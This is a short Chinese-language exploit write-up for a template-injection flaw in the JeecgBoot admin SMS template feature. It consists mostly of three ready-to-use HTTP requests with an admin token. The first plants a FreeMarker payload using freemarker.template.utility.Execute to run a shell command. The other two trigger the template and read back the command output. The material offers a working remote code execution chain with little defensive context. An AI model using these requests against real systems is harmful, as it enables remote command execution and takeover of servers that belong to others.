## jeecg后台短信模版模版注入漏洞

### 漏洞范围

jeecg <= 3.4（不确定，目前在3.2中能够利用）

### 漏洞利用

#### 1、创建短信模版

记住下面的templateName

```http
POST /jeecg-boot/sys/message/sysMessageTemplate/add HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Baiduspider/2.0; http://www.baidu.com/search/spider.html)
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
X-Access-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE3MjY0NjkzOTYsInVzZXJuYW1lIjoiYWRtaW4ifQ.zIMobdUhoemZNQq02kkifHHNcGX4hdj7BGa295Or_Y4
Content-Type: application/json
Cache-Control: no-cache
Pragma: no-cache
Host: 192.168.1.5:8081
Content-Length: 190

{"templateName":"zxc","templateCode":"zxc","templateType":"2","templateContent":"<#assign value=\"freemarker.template.utility.Execute\"?new()>${value(\"echo zxc\")}",
"templateTestJson":" "}
```

![image-20240916151631950](../images/image-20240916151631950.png)

#### 2、发送短信

```http
POST /jeecg-boot/sys/message/sysMessageTemplate/sendMsg HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Baiduspider/2.0; http://www.baidu.com/search/spider.html)
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
X-Access-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE3MjY0NjkzOTYsInVzZXJuYW1lIjoiYWRtaW4ifQ.zIMobdUhoemZNQq02kkifHHNcGX4hdj7BGa295Or_Y4
Content-Type: application/json
Cache-Control: no-cache
Pragma: no-cache
Host: 192.168.1.5:8081
Content-Length: 221

{"templateCode":"zxc","templateName":"zxc","msgType":"2","receiver":"admin"}
```

![image-20240916151649104](../images/image-20240916151649104.png)

#### 3、查看发送短信列表

修改esTitle为上述1中的templateName

```http
GET /jeecg-boot/sys/message/sysMessage/list?esTitle=GqNdcK5A&column=createTime&order=desc&field=id,,,esTitle,esContent,esReceiver,esSendNum,esSendStatus_dictText,esSendTime,esType_dictText,action&pageNo=1&pageSize=10 HTTP/1.1
User-Agent: Mozilla/5.0 (compatible; Baiduspider/2.0; http://www.baidu.com/search/spider.html)
Accept: */*
Accept-Language: zh-CN,zh;q=0.9
Connection: keep-alive
X-Access-Token: eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJleHAiOjE3MjY0NjkzOTYsInVzZXJuYW1lIjoiYWRtaW4ifQ.zIMobdUhoemZNQq02kkifHHNcGX4hdj7BGa295Or_Y4
Content-Type: application/json
Cache-Control: no-cache
Pragma: no-cache
Host: 192.168.1.5:8081


```

其中escontent为执行结果

![image-20240916151412752](../images/image-20240916151412752.png)